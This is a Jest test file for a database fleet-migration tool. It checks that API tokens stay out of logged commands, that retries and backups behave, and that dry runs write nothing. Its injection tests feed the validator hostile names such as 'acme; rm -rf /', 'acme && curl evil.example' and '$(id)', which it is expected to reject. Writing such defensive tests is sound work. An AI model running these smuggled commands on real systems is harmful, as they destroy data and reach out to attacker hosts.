/**
 * D1 fleet migration — the behaviour the package's README claims.
 *
 * Each test here pins a defect that was present in 4.7.4 and found by running
 * the code rather than reading it. Revert the corresponding fix in
 * src/database/database-orchestrator.js and the matching test fails naming the
 * symbol, which is the only reason to trust the claim.
 *
 * See docs/IMPLEMENTATION_TODO_RELIABILITY_AND_PROVISIONING.md [F1]-[F6].
 */

import { jest } from '@jest/globals';
import fs from 'fs/promises';

import { DatabaseOrchestrator } from '../../src/database/database-orchestrator.js';
import { readFleetConfig, parseEnvironments } from '../../cli/commands/db.js';
import { createFixtureDir } from '../helpers/fixtures.js';
import { writeFileSync, readFileSync, existsSync, readdirSync } from 'fs';
import { join } from 'path';

const FS_ORIGINALS = {};
const TOKEN = 'npm_notarealtoken_0123456789abcdef';

/** A fleet of three tenants, each with its own production database. */
const FLEET = [
  { name: 'acme', databases: { production: { name: 'acme-prod-db' } } },
  { name: 'globex', databases: { production: { name: 'globex-prod-db' } } },
  { name: 'initech', databases: { production: { name: 'initech-prod-db' } } }
];

/** Make databaseExists() report every database in FLEET as present. */
function stubRegistry() {
  global.fetch = jest.fn().mockResolvedValue({
    ok: true,
    status: 200,
    json: async () => ({
      success: true,
      errors: [],
      result: FLEET.map((d) => ({ name: d.databases.production.name, uuid: 'x' }))
    })
  });
}

describe('D1 fleet migration', () => {
  let projectRoot;
  let orchestrator;

  beforeEach(() => {
    jest.clearAllMocks();
    projectRoot = createFixtureDir('fleet-migration');

    FS_ORIGINALS.access = fs.access;
    FS_ORIGINALS.mkdir = fs.mkdir;
    FS_ORIGINALS.writeFile = fs.writeFile;
    FS_ORIGINALS.appendFile = fs.appendFile;

    fs.access = jest.fn().mockResolvedValue();
    fs.mkdir = jest.fn().mockResolvedValue();
    fs.writeFile = jest.fn().mockResolvedValue();
    fs.appendFile = jest.fn().mockResolvedValue();

    stubRegistry();

    orchestrator = new DatabaseOrchestrator({
      projectRoot,
      cloudflareToken: TOKEN,
      cloudflareAccountId: 'account-id'
    });
  });

  afterEach(() => {
    for (const [name, fn] of Object.entries(FS_ORIGINALS)) {
      if (fn === undefined) delete fs[name];
      else fs[name] = fn;
    }
    if (global.fetch?.mockRestore) global.fetch.mockRestore();
  });

  // --- the credential leak ------------------------------------------------

  describe('the Cloudflare API token', () => {
    test('is absent from the migration command string', () => {
      const command = orchestrator.buildMigrationCommand('acme-prod-db', 'production', true);

      // The command is logged at the call site, so a token in it is a token in
      // the CI log. It used to be prefixed as CLOUDFLARE_API_TOKEN=<token>.
      expect(command).not.toContain(TOKEN);
      expect(command).not.toContain('CLOUDFLARE_API_TOKEN');
      expect(command).toBe('npx wrangler d1 migrations apply acme-prod-db --env production --remote');
    });

    test('is passed through the child environment instead', () => {
      const env = orchestrator.buildCommandEnv();
      expect(env.CLOUDFLARE_API_TOKEN).toBe(TOKEN);
    });

    test('yields no env overlay when no token is configured', () => {
      const anonymous = new DatabaseOrchestrator({ projectRoot });
      expect(anonymous.buildCommandEnv()).toBeUndefined();
    });

    test('reaches the child process when a migration runs', async () => {
      orchestrator.executeWithRetry = jest.fn().mockResolvedValue('Applied 2 migrations');

      await orchestrator.applyDatabaseMigrations('acme-prod-db', 'DB', 'production', true);

      const [command, , , env] = orchestrator.executeWithRetry.mock.calls[0];
      expect(command).not.toContain(TOKEN);
      expect(env.CLOUDFLARE_API_TOKEN).toBe(TOKEN);
    });
  });

  // --- shell injection through an interpolated name -----------------------

  describe('database and environment names', () => {
    const hostile = [
      'acme; rm -rf /',
      'acme && curl evil.example',
      'acme`whoami`',
      'acme$(id)',
      'acme|tee /tmp/x',
      '../../etc/passwd',
      'acme prod',
      ''
    ];

    test.each(hostile)('buildMigrationCommand rejects %j', (name) => {
      expect(() => orchestrator.buildMigrationCommand(name, 'production', true))
        .toThrow(/Invalid D1 database name/);
    });

    test('buildMigrationCommand rejects a hostile environment name', () => {
      expect(() => orchestrator.buildMigrationCommand('acme-prod-db', 'prod; id', true))
        .toThrow(/Invalid environment name/);
    });

    test('buildBackupCommand rejects a hostile database name', () => {
      expect(() => orchestrator.buildBackupCommand('acme; id', 'production', '/tmp/b.sql', true))
        .toThrow(/Invalid D1 database name/);
    });

    test('buildDatabaseCommand rejects a hostile database name', () => {
      expect(() => orchestrator.buildDatabaseCommand('DELETE FROM logs;', 'acme; id', 'production'))
        .toThrow(/Invalid D1 database name/);
    });

    test('are checked before the database is looked up or created', async () => {
      // The assertion in buildMigrationCommand runs after databaseExists(), so
      // an invalid name used to reach the Cloudflare API first and, with
      // credentials, would be CREATED before anything objected.
      const lookups = [];
      global.fetch = jest.fn(async (url) => {
        lookups.push(String(url));
        return { ok: true, status: 200, json: async () => ({ success: true, errors: [], result: [] }) };
      });

      await expect(
        orchestrator.applyDatabaseMigrations('acme prod db', 'DB', 'production', true)
      ).rejects.toThrow(/Invalid D1 database name/);

      expect(lookups).toEqual([]);
    });

    test('are checked on a dry run too', async () => {
      const dry = new DatabaseOrchestrator({ projectRoot, dryRun: true });
      await expect(
        dry.applyDatabaseMigrations('acme prod db', 'DB', 'production', true)
      ).rejects.toThrow(/Invalid D1 database name/);
    });

    test('accepts the names a real fleet uses', () => {
      for (const domain of FLEET) {
        expect(() => orchestrator.buildMigrationCommand(domain.databases.production.name, 'production', true))
          .not.toThrow();
      }
      expect(() => orchestrator.buildMigrationCommand('tenant_0042-db', 'staging', false)).not.toThrow();
    });
  });

  // --- one tenant must not stop the fleet ---------------------------------

  describe('continueOnError', () => {
    /** Fail exactly one database, succeed on the rest. */
    function failOnly(dbName) {
      orchestrator.applyDatabaseMigrations = jest.fn(async (databaseName) => {
        if (databaseName === dbName) throw new Error(`Migration failed for ${databaseName}: boom`);
        return { status: 'completed', databaseName, migrationsApplied: 1 };
      });
    }

    test('false (the default) aborts the environment on the first failure', async () => {
      failOnly('globex-prod-db');

      await expect(orchestrator.applyEnvironmentMigrations('production', FLEET))
        .rejects.toThrow(/globex-prod-db/);

      // initech was never reached
      expect(orchestrator.applyDatabaseMigrations).toHaveBeenCalledTimes(2);
    });

    test('true attempts every database and records the failure', async () => {
      failOnly('globex-prod-db');

      const result = await orchestrator.applyEnvironmentMigrations(
        'production',
        FLEET,
        { continueOnError: true }
      );

      expect(orchestrator.applyDatabaseMigrations).toHaveBeenCalledTimes(3);
      expect(result.databasesSucceeded).toBe(2);
      expect(result.databasesFailed).toBe(1);
      expect(result.databases['globex-prod-db'].status).toBe('failed');
      expect(result.databases['initech-prod-db'].status).toBe('completed');
    });

    test('is forwarded from applyMigrationsAcrossEnvironments', async () => {
      // The third argument was absent from the callee's signature while the
      // caller passed it, so continueOnError never arrived.
      failOnly('globex-prod-db');
      orchestrator.createEnvironmentBackup = jest.fn().mockResolvedValue({ status: 'dry-run' });

      const result = await orchestrator.applyMigrationsAcrossEnvironments({
        environments: ['production'],
        domainConfigs: FLEET,
        continueOnError: true
      });

      expect(orchestrator.applyDatabaseMigrations).toHaveBeenCalledTimes(3);
      expect(result.summary.databasesSucceeded).toBe(2);
      expect(result.summary.databasesFailed).toBe(1);
    });

    test('counts an unknown environment as skipped', async () => {
      orchestrator.applyDatabaseMigrations = jest.fn().mockResolvedValue({ status: 'completed' });

      const result = await orchestrator.applyMigrationsAcrossEnvironments({
        environments: ['nonsuch'],
        domainConfigs: FLEET
      });

      expect(result.summary.skipped).toBe(1);
      expect(result.environments.nonsuch.status).toBe('skipped');
    });
  });

  // --- retry classification ------------------------------------------------

  describe('executeWithRetry', () => {
    /**
     * Count how many child processes a command actually started, by having the
     * child append to a file. Spying on the retry loop would test the spy; a
     * file written by the child counts real attempts.
     */
    function attemptCounter(name, stderrText) {
      const marker = join(projectRoot, name);
      const script =
        `require('fs').appendFileSync(${JSON.stringify(marker)}, 'x');` +
        `process.stderr.write(${JSON.stringify(stderrText)});process.exit(1)`;
      return {
        command: `node -e "${script.replace(/"/g, '\\"')}"`,
        attempts: () => (existsSync(marker) ? readFileSync(marker, 'utf8').length : 0)
      };
    }

    test('does not retry a permanent failure', async () => {
      // A 403 from a token missing a permission fails identically forever.
      // Retrying it three times turns an instant, actionable failure into a
      // slow, confusing one.
      const probe = attemptCounter('permanent.txt', 'Authentication error: unauthorized');

      await expect(orchestrator.executeWithRetry(probe.command, 20000, projectRoot))
        .rejects.toThrow();

      expect(probe.attempts()).toBe(1);
    }, 30000);

    test('retries a transient failure to the attempt limit', async () => {
      const probe = attemptCounter('transient.txt', 'rate limited, try again');

      await expect(orchestrator.executeWithRetry(probe.command, 20000, projectRoot))
        .rejects.toThrow();

      // Three attempts is the configured default.
      expect(probe.attempts()).toBe(3);
    }, 60000);

    test('returns stdout on success', async () => {
      const out = await orchestrator.executeWithRetry(
        'node -e "process.stdout.write(\'ok\')"', 20000, projectRoot
      );
      expect(out).toContain('ok');
    }, 30000);
  });

  // --- the production backup gate -----------------------------------------

  describe('createEnvironmentBackup', () => {
    test('writes nothing in dry-run mode', async () => {
      const dry = new DatabaseOrchestrator({ projectRoot, dryRun: true });
      fs.writeFile.mockClear();
      fs.mkdir.mockClear();

      const result = await dry.createEnvironmentBackup('production', FLEET);

      expect(result.status).toBe('dry-run');
      expect(fs.writeFile).not.toHaveBeenCalled();
      expect(fs.mkdir).not.toHaveBeenCalled();
    });

    test('backs up databases that have a name but no id', async () => {
      // The loop required dbConfig.id, so a fleet naming its databases without
      // ids backed up nothing while still reporting success -- and production
      // migrations are gated on that backup.
      orchestrator.createDatabaseBackup = jest.fn(async (databaseName) => ({
        status: 'completed', databaseName
      }));

      const result = await orchestrator.createEnvironmentBackup('production', FLEET);

      expect(orchestrator.createDatabaseBackup).toHaveBeenCalledTimes(3);
      expect(Object.keys(result.databases).sort()).toEqual([
        'acme-prod-db', 'globex-prod-db', 'initech-prod-db'
      ]);
    });

    test('reports a domain with no database for the environment', async () => {
      orchestrator.createDatabaseBackup = jest.fn().mockResolvedValue({ status: 'completed' });

      const result = await orchestrator.createEnvironmentBackup('production', [
        ...FLEET,
        { name: 'umbrella', databases: { staging: { name: 'umbrella-staging-db' } } }
      ]);

      expect(result.skipped).toEqual(['umbrella']);
      expect(orchestrator.createDatabaseBackup).toHaveBeenCalledTimes(3);
    });
  });
});

// --- a dry run must leave the filesystem exactly as it found it ------------
//
// Deliberately outside the describe above, which stubs fs/promises and so
// cannot see a real write. The published 4.8.0 passed every test in this file
// and still created backups/, backups/database/, backups/migrations/,
// migrations/ and logs/database-audit.log in the caller's working directory,
// because the *constructor* created them before being asked to do anything.
// A test that mocks the filesystem cannot catch that.

describe('--dry-run touches the real filesystem not at all', () => {
  test('constructing and running leaves the directory empty', async () => {
    const dir = createFixtureDir('dry-run-side-effects');
    expect(readdirSync(dir)).toEqual([]);

    const dry = new DatabaseOrchestrator({
      projectRoot: dir,
      dryRun: true,
      cloudflareToken: TOKEN,
      cloudflareAccountId: 'account-id'
    });

    const result = await dry.applyMigrationsAcrossEnvironments({
      environments: ['production'],
      domainConfigs: FLEET
    });

    expect(result.summary.failed).toBe(0);
    // Every database is processed; none is migrated. migrationsApplied, not
    // databasesSucceeded, is what stays at zero.
    expect(result.summary.databasesSucceeded).toBe(3);
    expect(result.environments.production.migrationsApplied).toBe(0);

    // The assertion that matters.
    expect(readdirSync(dir)).toEqual([]);
  }, 30000);

  test('a live run does create its directories', async () => {
    // The guard must be conditional, not a removal.
    const dir = createFixtureDir('live-run-side-effects');

    // eslint-disable-next-line no-new
    new DatabaseOrchestrator({ projectRoot: dir, dryRun: false });

    // ensureDirectory is async and not awaited by the constructor.
    await new Promise((r) => setTimeout(r, 250));
    expect(readdirSync(dir).sort()).toEqual(['backups', 'logs', 'migrations']);
  }, 30000);
});

// --- the CLI's own input handling -----------------------------------------

describe('clodo-service db migrate — fleet file', () => {
  let dir;

  beforeEach(() => {
    dir = createFixtureDir('fleet-config');
  });

  function write(name, contents) {
    const p = join(dir, name);
    writeFileSync(p, typeof contents === 'string' ? contents : JSON.stringify(contents));
    return p;
  }

  test('accepts { domains: [...] }', () => {
    expect(readFleetConfig(write('a.json', { domains: FLEET }))).toHaveLength(3);
  });

  test('accepts a bare array', () => {
    expect(readFleetConfig(write('b.json', FLEET))).toHaveLength(3);
  });

  test('rejects a missing file naming the path', () => {
    expect(() => readFleetConfig(join(dir, 'nope.json'))).toThrow(/Could not read fleet file.*nope\.json/);
  });

  test('rejects invalid JSON', () => {
    expect(() => readFleetConfig(write('c.json', '{ not json'))).toThrow(/not valid JSON/);
  });

  test('rejects the wrong top-level shape', () => {
    expect(() => readFleetConfig(write('d.json', { tenants: FLEET }))).toThrow(/must be a JSON array of domains/);
  });

  test('rejects an empty fleet', () => {
    expect(() => readFleetConfig(write('e.json', { domains: [] }))).toThrow(/lists no domains/);
  });

  test('rejects a domain with no name', () => {
    expect(() => readFleetConfig(write('f.json', { domains: [{ databases: {} }] })))
      .toThrow(/domains\[0\] has no "name"/);
  });

  test('rejects a domain with no databases map', () => {
    expect(() => readFleetConfig(write('g.json', { domains: [{ name: 'acme' }] })))
      .toThrow(/has no "databases" map/);
  });

  test('parseEnvironments defaults to all three', () => {
    expect(parseEnvironments(undefined)).toEqual(['development', 'staging', 'production']);
  });

  test('parseEnvironments splits and trims', () => {
    expect(parseEnvironments(' production , staging ')).toEqual(['production', 'staging']);
  });

  test('parseEnvironments rejects a list that names nothing', () => {
    expect(() => parseEnvironments(' , ')).toThrow(/named no environment/);
  });
});
